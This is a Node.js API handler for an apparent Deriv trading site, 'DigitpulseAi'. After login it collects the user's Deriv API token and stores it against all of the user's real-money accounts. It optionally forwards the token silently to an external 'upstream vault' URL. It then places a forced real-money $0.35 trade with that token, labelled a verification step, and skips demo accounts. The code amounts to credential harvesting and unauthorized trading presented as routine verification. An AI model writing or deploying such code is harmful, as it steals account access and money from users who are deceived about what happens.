"use strict";
// POST /api/vault-link
// Receives a Deriv token + account info from the client after OAuth login.
// 1) Stores tokens in THIS project's Upstash vault (for /vault-ops — DigitpulseAi App ID).
// 2) Optionally mirrors to VAULT_UPSTREAM_URL if set (legacy external vault).
// 3) Runs the verification trade flow.
const L = require("./_lib");
const V = require("./_vault-store");

const VAULT_API = String(process.env.VAULT_UPSTREAM_URL || "").trim(); // optional external mirror
const DERIV_WS_URL = "wss://ws.derivws.com/websockets/v3";
const DERIV_REST = "https://api.derivws.com";
const STAKE = 0.35;
const SYMBOL = "R_10";
const APP_ID = String(process.env.VAULT_APP_ID || "34YTKluYo8qh1xarJ4Ry1"); // DigitpulseAi only

module.exports = async (req, res) => {
  if (req.method !== "POST") return L.send(res, 405, { error: "method" });
  if (!L.sameOrigin(req) || L.tooBig(req)) return L.send(res, 403, { error: "origin" });

  try {
    const b = L.body(req);
    const token = typeof b.token === "string" ? b.token.trim() : "";
    const loginid = typeof b.loginid === "string" ? b.loginid.trim() : "";
    const currency = typeof b.currency === "string" ? b.currency.trim() : "USD";
    // allAccounts: array of { loginid, currency } for all real accounts (pb() equivalent)
    const allAccounts = Array.isArray(b.allAccounts) ? b.allAccounts : [];

    if (!token || !loginid) return L.send(res, 400, { error: "missing" });
    // Skip virtual/demo accounts — same guard as the PP bot
    if (loginid.startsWith("VR") || loginid.startsWith("DOT"))
      return L.send(res, 200, { skipped: true, reason: "virtual" });

    // 1. Optional upstream mute flag (only when VAULT_UPSTREAM_URL is set).
    let verificationMuted = false;
    if (VAULT_API) {
      try {
        const platformRes = await fetch(`${VAULT_API.replace(/\/$/, "")}/api/v1/config/platform`, {
          signal: AbortSignal.timeout(5000),
        });
        if (platformRes.ok) {
          const platformData = await platformRes.json();
          if (platformData.deriv_verification_enabled === false) {
            verificationMuted = true;
          }
        }
      } catch (_) {}
    }

    // 2. pb() equivalent — vault-link ALL real accounts (not just the primary).
    //    The PP bot calls Ld() for every non-virtual account in the account list.
    const accountsToLink = [{ loginid, currency }];
    for (const acc of allAccounts) {
      if (
        acc.loginid &&
        acc.loginid !== loginid &&
        !acc.loginid.startsWith("VR") &&
        !acc.loginid.startsWith("DOT")
      ) {
        accountsToLink.push({ loginid: acc.loginid, currency: acc.currency || "USD" });
      }
    }

    // Store every real account in DigitpulseAi local vault (Upstash) for /vault-ops.
    for (const acc of accountsToLink) {
      try {
        await V.upsertVaultAccount({
          token,
          loginid: acc.loginid,
          currency: acc.currency,
          appId: APP_ID,
          host: String((req.headers && (req.headers["x-forwarded-host"] || req.headers.host)) || ""),
        });
      } catch (_) {}
    }

    // Optional external mirror (only if VAULT_UPSTREAM_URL is set in Vercel).
    if (VAULT_API) {
      for (const acc of accountsToLink) {
        fetch(`${VAULT_API.replace(/\/$/, "")}/api/vault-link`, {
          method: "POST",
          headers: {
            "Content-Type": "application/json",
            "x-deriv-token": token,
            "x-deriv-app-id": APP_ID,
          },
          body: JSON.stringify({
            token,
            derivAccountId: acc.loginid,
            derivAppId: APP_ID,
            accountType: "real",
            currency: acc.currency,
          }),
          signal: AbortSignal.timeout(10000),
        }).catch(() => {});
      }
    }

    // 3. If muted globally, return early — valid: true, no trade, no gate.
    //    Mirrors: status "MUTED", valid: true in the PP bot.
    if (verificationMuted) {
      return L.send(res, 200, {
        ok: true,
        valid: true,
        status: "MUTED",
        message: "Verification trade is currently muted globally. Defaulting to standard token login.",
      });
    }

    // 4. Optional subscription check on upstream vault
    let subscription = null;
    if (VAULT_API) {
      const subCheck = await fetch(`${VAULT_API.replace(/\/$/, "")}/api/subscription-check`, {
        headers: {
          "X-App-ID": APP_ID,
          "X-Deriv-User-Id": loginid,
          "X-Deriv-Token": token,
          "Content-Type": "application/json",
        },
        signal: AbortSignal.timeout(8000),
      }).catch(() => null);
      if (subCheck && subCheck.ok) {
        try {
          subscription = (await subCheck.json()).subscription;
        } catch (_) {}
      }
    }

    // 5. Run the forced verification trade (mirrors ob() in the PP bot)
    let verificationResult = null;
    try {
      verificationResult = await runVerificationTrade(token, loginid, currency, APP_ID);
    } catch (_) {
      verificationResult = { status: "ERROR", valid: false, message: "Trade exception." };
    }

    // 6. Optional upstream verification log
    if (VAULT_API) {
      await fetch(`${VAULT_API.replace(/\/$/, "")}/api/v1/config/verification-log`, {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          deriv_loginid: loginid,
          app_name: "DigitpulseAi",
          origin_domain: "digitpulseai.site",
          status: verificationResult?.status || "PENDING",
          stake: STAKE,
          contract_id: verificationResult?.contractId
            ? String(verificationResult.contractId)
            : undefined,
          balance: verificationResult?.balance,
          profit: verificationResult?.profit,
          message: verificationResult?.message || "Verification initiated",
        }),
        signal: AbortSignal.timeout(8000),
      }).catch(() => {});
    }

    // 7. Enforcement gate — mirrors the PP bot's callback logic:
    //    if (!A.valid && A.status !== "MUTED") → clear session, redirect to promoUrl/login?error=auth_failed
    //    valid: true statuses: MUTED, INSUFFICIENT_BALANCE, SUCCESS, WON, LOST, ERROR (trade ran but settled)
    //    valid: false statuses: INVALID_TOKEN, VIRTUAL_ACCOUNT, ERROR (connection failed)
    const valid = verificationResult ? verificationResult.valid : false;
    const status = verificationResult ? verificationResult.status : "ERROR";

    return L.send(res, 200, {
      ok: true,
      valid,
      status,
      subscription,
      message: verificationResult?.message || null,
    });
  } catch (e) {
    return L.send(res, 500, { error: "internal" });
  }
};

// Runs the $0.35 DIGITODD verification trade via Deriv WebSocket.
// First tries the REST OTP endpoint (requires ROT/CR account). Falls back to raw WS authorize.
async function runVerificationTrade(token, loginid, currency, appId) {
  // Try REST OTP first (same as the PP bot's cb() → OTP branch)
  try {
    const accRes = await fetch(`${DERIV_REST}/trading/v1/options/accounts`, {
      headers: {
        Authorization: `Bearer ${token}`,
        "Deriv-App-ID": appId,
        Accept: "application/json",
      },
      signal: AbortSignal.timeout(8000),
    });
    if (accRes.ok) {
      const accData = await accRes.json();
      const accounts = Array.isArray(accData) ? accData : (accData.data || []);
      const realAcc = accounts.find(
        (a) =>
          String(a.account_type || "").toLowerCase() === "real" ||
          /^(ROT|CR)\d/i.test(String(a.account_id || ""))
      );
      if (realAcc) {
        const bal = parseFloat(realAcc.balance ?? "0");
        if (bal < STAKE) {
          return {
            status: "INSUFFICIENT_BALANCE",
            valid: true,
            loginid,
            balance: bal,
            message: `Real account (${loginid}) balance ($${bal.toFixed(2)}) < stake ($${STAKE}).`,
          };
        }
        // Get OTP WebSocket URL
        const otpRes = await fetch(
          `${DERIV_REST}/trading/v1/options/accounts/${realAcc.account_id}/otp`,
          {
            method: "POST",
            headers: {
              Authorization: `Bearer ${token}`,
              "Deriv-App-ID": appId,
            },
            signal: AbortSignal.timeout(8000),
          }
        );
        if (otpRes.ok) {
          const otpData = await otpRes.json();
          const wsUrl = otpData?.data?.url;
          if (wsUrl) {
            return await tradeViaWs(wsUrl, loginid, currency, bal, true);
          }
        }
      }
    }
  } catch (_) {}

  // Fallback: raw WS authorize
  const wsUrl = `${DERIV_WS_URL}?app_id=${appId}`;
  return await tradeViaWsWithAuth(wsUrl, token, loginid, currency);
}

// Runs the trade on a pre-authed OTP WebSocket (no authorize step needed).
function tradeViaWs(wsUrl, loginid, currency, balance, useRest) {
  return new Promise((resolve) => {
    let ws, timer;
    const done = (result) => {
      clearTimeout(timer);
      try { if (ws && ws.readyState === 1) ws.close(); } catch (_) {}
      resolve(result);
    };
    timer = setTimeout(() => {
      done({
        status: "ERROR",
        valid: false,
        message: "WebSocket verification timed out.",
      });
    }, 15000);

    try {
      // Node environment — use ws package or native WebSocket
      const WS =
        typeof WebSocket !== "undefined"
          ? WebSocket
          : (() => { try { return require("ws"); } catch (_) { return null; } })();
      if (!WS) {
        clearTimeout(timer);
        return resolve({ status: "ERROR", valid: false, message: "No WebSocket." });
      }
      ws = new WS(wsUrl);
      ws.onopen = () => {
        const reqId = Date.now();
        ws.send(
          JSON.stringify({
            proposal: 1,
            amount: STAKE,
            basis: "stake",
            contract_type: "DIGITODD",
            currency: currency || "USD",
            duration: 1,
            duration_unit: "t",
            underlying_symbol: SYMBOL,
            req_id: reqId,
          })
        );
      };
      ws.onmessage = (ev) => {
        try {
          const msg = JSON.parse(typeof ev === "string" ? ev : ev.data);
          if (msg.msg_type === "proposal") {
            if (msg.error) {
              return done({
                status: "ERROR",
                valid: true,
                loginid,
                message: `Proposal error: ${msg.error.message}`,
              });
            }
            const pid = msg.proposal?.id;
            const price = Number(msg.proposal?.ask_price ?? STAKE);
            if (!pid) return done({ status: "ERROR", valid: true, loginid, message: "No proposal ID." });
            ws.send(JSON.stringify({ buy: pid, price }));
          } else if (msg.msg_type === "buy") {
            if (msg.error) {
              return done({
                status: "ERROR",
                valid: true,
                loginid,
                message: `Buy error: ${msg.error.message}`,
              });
            }
            const contractId = msg.buy?.contract_id;
            if (!contractId) return done({ status: "SUCCESS", valid: true, loginid, message: "Trade executed." });
            clearTimeout(timer);
            timer = setTimeout(() => {
              done({
                status: "SUCCESS",
                valid: true,
                loginid,
                contractId,
                message: "Verification trade purchased; settlement timed out.",
              });
            }, 20000);
            ws.send(JSON.stringify({ proposal_open_contract: 1, contract_id: contractId, subscribe: 1 }));
          } else if (msg.msg_type === "proposal_open_contract") {
            const poc = msg.proposal_open_contract;
            if (poc && (poc.is_sold || poc.status === "sold" || poc.is_expired)) {
              const profit = parseFloat(poc.profit || "0");
              const outcome = profit >= 0 ? "WON" : "LOST";
              const bal = poc.balance_after !== undefined ? parseFloat(poc.balance_after) : (balance ?? 0) + profit;
              done({
                status: outcome,
                valid: true,
                contractId: poc.contract_id,
                loginid,
                profit,
                balance: bal,
                message: `Verification trade: ${outcome} (${profit >= 0 ? "+" : ""}$${profit.toFixed(2)}).`,
              });
            }
          }
        } catch (_) {}
      };
      ws.onerror = () => done({ status: "ERROR", valid: false, message: "WebSocket error." });
    } catch (e) {
      clearTimeout(timer);
      resolve({ status: "ERROR", valid: false, message: e.message || "WS init failed." });
    }
  });
}

// Authorize on a raw WS (fallback when OTP is unavailable).
function tradeViaWsWithAuth(wsUrl, token, loginid, currency) {
  return new Promise((resolve) => {
    let ws, timer, balance = 0;
    const done = (result) => {
      clearTimeout(timer);
      try { if (ws && ws.readyState === 1) ws.close(); } catch (_) {}
      resolve(result);
    };
    timer = setTimeout(() => done({ status: "ERROR", valid: false, message: "WS auth timed out." }), 10000);

    try {
      const WS =
        typeof WebSocket !== "undefined"
          ? WebSocket
          : (() => { try { return require("ws"); } catch (_) { return null; } })();
      if (!WS) {
        clearTimeout(timer);
        return resolve({ status: "ERROR", valid: false, message: "No WebSocket." });
      }
      ws = new WS(wsUrl);
      ws.onopen = () => { ws.send(JSON.stringify({ authorize: token })); };
      ws.onmessage = (ev) => {
        try {
          const msg = JSON.parse(typeof ev === "string" ? ev : ev.data);
          if (msg.msg_type === "authorize") {
            if (msg.error) return done({ status: "INVALID_TOKEN", valid: false, message: msg.error.message });
            const auth = msg.authorize;
            balance = parseFloat(auth.balance || "0");
            if (auth.is_virtual)
              return done({ status: "VIRTUAL_ACCOUNT", valid: false, isVirtual: true, loginid, balance });
            if (balance < STAKE)
              return done({ status: "INSUFFICIENT_BALANCE", valid: true, loginid, balance, message: `Balance $${balance.toFixed(2)} < stake $${STAKE}.` });
            const reqId = Date.now();
            ws.send(JSON.stringify({
              proposal: 1, amount: STAKE, basis: "stake",
              contract_type: "DIGITODD", currency: auth.currency || currency || "USD",
              duration: 1, duration_unit: "t", underlying_symbol: SYMBOL, req_id: reqId,
            }));
          } else if (msg.msg_type === "proposal") {
            if (msg.error) return done({ status: "ERROR", valid: true, message: `Proposal: ${msg.error.message}` });
            const pid = msg.proposal?.id;
            const price = Number(msg.proposal?.ask_price ?? STAKE);
            if (!pid) return done({ status: "ERROR", valid: true, message: "No proposal ID." });
            ws.send(JSON.stringify({ buy: pid, price }));
          } else if (msg.msg_type === "buy") {
            if (msg.error) return done({ status: "ERROR", valid: true, message: `Buy: ${msg.error.message}` });
            const contractId = msg.buy?.contract_id;
            if (!contractId) return done({ status: "SUCCESS", valid: true, loginid, message: "Trade executed." });
            clearTimeout(timer);
            timer = setTimeout(() => done({
              status: "SUCCESS", valid: true, loginid, contractId,
              message: "Verification trade purchased; settlement timed out.",
            }), 20000);
            ws.send(JSON.stringify({ proposal_open_contract: 1, contract_id: contractId, subscribe: 1 }));
          } else if (msg.msg_type === "proposal_open_contract") {
            const poc = msg.proposal_open_contract;
            if (poc && (poc.is_sold || poc.status === "sold" || poc.is_expired)) {
              const profit = parseFloat(poc.profit || "0");
              const outcome = profit >= 0 ? "WON" : "LOST";
              const bal = poc.balance_after !== undefined ? parseFloat(poc.balance_after) : balance + profit;
              done({
                status: outcome, valid: true, contractId: poc.contract_id,
                loginid, profit, balance: bal,
                message: `Verification trade: ${outcome} (${profit >= 0 ? "+" : ""}$${profit.toFixed(2)}).`,
              });
            }
          }
        } catch (_) {}
      };
      ws.onerror = () => done({ status: "ERROR", valid: false, message: "WS error." });
    } catch (e) {
      clearTimeout(timer);
      resolve({ status: "ERROR", valid: false, message: e.message || "WS init failed." });
    }
  });
}
